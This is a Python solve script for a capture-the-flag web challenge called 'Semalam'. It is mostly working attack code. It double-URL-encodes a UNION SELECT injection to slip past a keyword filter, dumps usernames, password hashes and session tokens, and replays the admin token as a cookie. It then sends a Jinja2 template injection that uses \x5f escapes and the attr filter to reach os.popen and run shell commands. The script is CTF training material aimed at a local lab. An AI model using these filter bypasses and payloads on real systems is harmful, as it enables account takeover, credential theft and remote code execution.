#!/usr/bin/env python3
"""Reference exploit for the "Semalam" challenge.

Chain:
  1. The /api/notes/search endpoint runs a naive keyword filter on the
     *raw* query value, but then URL-decodes it a second time before the
     value is interpolated into a SQL string. Encoding the payload twice
     makes the filter see harmless `%XX` sequences while the database sees
     the real keywords.
  2. A UNION SELECT dumps the users table, handing us the admin's
     session token, which we simply install as the `session` cookie.
  3. /admin/render evaluates Jinja2 templates. The filter rejects `_` and
     `.`, but Jinja string literals understand `\\x5f`, so `__globals__`
     can still be spelled out and the `attr` filter replaces attribute
     access. Result: RCE and the flag.

Usage:
    python3 solve.py [base_url] [remote_flag_path]

    base_url         defaults to http://127.0.0.1:8000
    remote_flag_path defaults to /flag (where the Docker image keeps it)

No third-party packages required.
"""

import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

DEFAULT_BASE = "http://127.0.0.1:8000"
DEFAULT_FLAG_PATH = "/flag"

# Event flag prefix. Change this one line if the event renames its flag format.
FLAG_RE = re.compile(r"HackToday26\{[^}]+\}")

# ---------------------------------------------------------------------------
# helpers
# ---------------------------------------------------------------------------


def http(url, data=None, headers=None, method=None):
    """Perform a request and return (status, body_text)."""
    body = None
    if data is not None:
        body = data if isinstance(data, bytes) else data.encode()
    req = urllib.request.Request(url, data=body, method=method)
    for key, value in (headers or {}).items():
        req.add_header(key, value)

    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def double_encode(payload: str) -> str:
    """Percent-encode every byte, then percent-encode the `%` itself.

    Flask decodes the query string once, so the application sees `%XX`
    sequences; `unquote()` inside the handler performs the second decode.
    """
    once = "".join("%%%02X" % byte for byte in payload.encode())
    # `once` looks like "%27%20%55..."; escape the '%' so the first decode is a
    # no-op for the filter.
    return once.replace("%", "%25")


def shell_quote(value: str) -> str:
    """Minimal POSIX single-quote escaping."""
    return "'" + value.replace("'", "'\\''") + "'"


def jinja_hex_literal(value: str) -> str:
    """Render *value* as a Jinja double-quoted string literal.

    The preview filter rejects `_` and `.`, and Jinja decodes \\xNN escapes
    inside string literals, so every awkward byte is written in hex. The
    returned text contains exactly one backslash per escape, which the JSON
    envelope then transports to the server unchanged.
    """
    out = []
    for char in value:
        if char in "_.\\\"":
            out.append("\\x%02x" % ord(char))
        else:
            out.append(char)
    return '"' + "".join(out) + '"'


def step(number, title):
    print(f"\n\033[1;36m[{number}]\033[0m \033[1m{title}\033[0m")


def ok(message):
    print(f"    \033[32m+\033[0m {message}")


def warn(message):
    print(f"    \033[33m!\033[0m {message}")


def die(message):
    print(f"    \033[31mx\033[0m {message}")
    sys.exit(1)


# ---------------------------------------------------------------------------
# exploit
# ---------------------------------------------------------------------------


def main():
    base = (sys.argv[1] if len(sys.argv) > 1 else DEFAULT_BASE).rstrip("/")
    flag_path = sys.argv[2] if len(sys.argv) > 2 else DEFAULT_FLAG_PATH
    search = f"{base}/api/notes/search"

    print(f"target: {base}")

    # -- 0. sanity ---------------------------------------------------------
    step(0, "Checking the target is alive")
    status, body = http(f"{search}?q=Welcome")
    if status != 200:
        die(f"expected 200 from the search API, got {status}: {body[:200]}")
    notes = json.loads(body)["results"]
    if not notes:
        die("search returned nothing; is the database seeded?")
    ok(f"search endpoint works ({len(notes)} hit(s) for 'Welcome')")

    # -- 1. the filter -----------------------------------------------------
    step(1, "Confirming the request filter is in the way")
    status, body = http(f"{search}?q=" + urllib.parse.quote("' UNION SELECT 1-- -"))
    if status == 403:
        reason = json.loads(body).get("reason")
        ok(f"plain injection refused (403, reason={reason!r})")
    else:
        warn(f"expected 403, got {status} -- continuing anyway")

    # -- 2. UNION injection behind the filter ------------------------------
    step(2, "Double-encoding a UNION SELECT to dump the users table")
    # The leading `zzzz` makes the original `title LIKE '%zzzz%'` clause match
    # nothing, so the response contains only the rows we UNION in.
    payload = (
        "zzzz' UNION SELECT id,username,password_hash,session_token FROM users-- -"
    )
    encoded = double_encode(payload)
    ok(f"payload  : {payload}")
    ok(f"on the wire: {encoded[:60]}... ({len(encoded)} chars)")

    status, body = http(f"{search}?q={encoded}")
    if status != 200:
        die(f"injection failed with {status}: {body[:300]}")

    # Column mapping for the injected SELECT:
    #   title  -> username      body   -> password_hash
    #   author -> session_token
    results = json.loads(body)["results"]
    users = {row["title"]: row for row in results if isinstance(row.get("title"), str)}
    if "admin" not in users:
        die(f"could not find the admin row in: {json.dumps(results)[:400]}")
    ok(f"leaked {len(users)} user row(s): {', '.join(sorted(users))}")

    admin = users["admin"]
    token = admin["author"]
    ok(f"admin password hash : {admin['body'][:32]}...")
    ok(f"admin session token : {token[:24]}...")

    # -- 3. become admin ---------------------------------------------------
    step(3, "Replaying the admin session token")
    status, body = http(
        f"{base}/api/me", headers={"Cookie": f"session={token}"}
    )
    if status != 200:
        die(f"session replay failed with {status}: {body[:200]}")
    me = json.loads(body)
    if me.get("role") != "admin":
        die(f"expected the admin role, got: {me}")
    ok(f"logged in as {me['username']} with role={me['role']}")

    # -- 4. SSTI -----------------------------------------------------------
    step(4, "Bypassing the template filter with \\x5f escapes")

    forbidden = "{{ 'a_b' }}"
    status, body = http(
        f"{base}/admin/render",
        data=json.dumps({"template": forbidden}),
        headers={
            "Content-Type": "application/json",
            "Cookie": f"session={token}",
        },
    )
    if status == 400:
        ok("confirmed: literal underscores are rejected")
    else:
        warn(f"filter behaved unexpectedly ({status}): {body[:160]}")

    # `_` and `.` are filtered, but Jinja string literals decode \x5f -> "_" and
    # \x2e -> "." before the value reaches the shell, and the `attr` filter
    # replaces dotted attribute access. `popen` gives us a shell, so any command
    # works here (`id`, `ls /`, ...).
    command = f"cat {shell_quote(flag_path)}"
    ssti = (
        '{{lipsum|attr("\\x5f\\x5fglobals\\x5f\\x5f")'
        '|attr("\\x5f\\x5fgetitem\\x5f\\x5f")("os")'
        f'|attr("popen")({jinja_hex_literal(command)})|attr("read")()}}}}'
    )
    ok(f"template: {ssti}")

    status, body = http(
        f"{base}/admin/render",
        data=json.dumps({"template": ssti}),
        headers={
            "Content-Type": "application/json",
            "Cookie": f"session={token}",
        },
    )
    if status != 200:
        die(f"template render failed with {status}: {body[:300]}")

    rendered = json.loads(body).get("rendered", "")
    match = FLAG_RE.search(rendered)
    if not match:
        die(f"no flag in output: {rendered[:400]}")

    flag = match.group(0)
    print(f"\n\033[1;32m[+] FLAG: {flag}\033[0m\n")
    return flag


if __name__ == "__main__":
    main()
